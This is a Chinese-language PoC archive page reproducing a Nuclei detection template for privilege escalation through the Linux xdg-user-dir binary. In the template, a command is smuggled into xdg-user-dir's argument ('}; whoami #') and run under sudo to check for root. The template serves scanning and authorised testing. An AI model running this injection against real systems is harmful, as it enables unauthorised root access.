---
title: 'privesc-xdg-user-dir: xdg-user-dir - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: xdg-user-dir
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-xdg-user-dir.yaml
biupoc_url: https://poc.biu.life/ti/xg1trsVDcd7KqbhyShqmZO8OoTxowWt8e8KFDmVN2mlrRZP-8D9BMUU9o58QqVrHPX6eSSFnzhyQauvZM1TyeCgP4UHPjQ
references:
- https://wiki.archlinux.org/title/XDG_user_directories
- https://gtfobins.org/
- https://github.com/Frissi0n/GTFONow
- https://www.freedesktop.org/wiki/Software/xdg-user-dirs/
- https://raw.githubusercontent.com/Frissi0n/GTFONow/main/gtfonow/gtfonow.py
---

# privesc-xdg-user-dir: xdg-user-dir - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xg1trsVDcd7KqbhyShqmZO8OoTxowWt8e8KFDmVN2mlrRZP-8D9BMUU9o58QqVrHPX6eSSFnzhyQauvZM1TyeCgP4UHPjQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：xdg-user-dir
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The xdg-user-dir command is used to retrieve the path of a user's special directories, such as the user's home directory, desktop directory, download directory, and others, based on the XDG Base Directory Specification.

## PoC

```yaml
id: privesc-xdg-user-dir

info:
  name: xdg-user-dir - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The xdg-user-dir command is used to retrieve the path of a user's special directories, such as the user's home directory, desktop directory, download directory, and others, based on the XDG Base Directory Specification.
  reference:
    - https://gtfobins.github.io/gtfobins/xdg-user-dir/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,xdg-user-dir,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      xdg-user-dir '}; whoami #'

  - engine:
      - sh
      - bash
    source: |
      sudo xdg-user-dir '}; whoami #'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a004730450220151ca80975ed86a6c6a887c74ec01711ccb7e2f7d517d7eee94694593fd602cb02210081f4495053debe3233bffe261dfbe8170832543d71bbba7988256d85ed70b614:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-xdg-user-dir-xdg-user-dir-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-xdg-user-dir-xdg-user-dir-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-xdg-user-dir.yaml
- https://wiki.archlinux.org/title/XDG_user_directories
- https://gtfobins.org/
- https://github.com/Frissi0n/GTFONow
- https://www.freedesktop.org/wiki/Software/xdg-user-dirs/
- https://raw.githubusercontent.com/Frissi0n/GTFONow/main/gtfonow/gtfonow.py
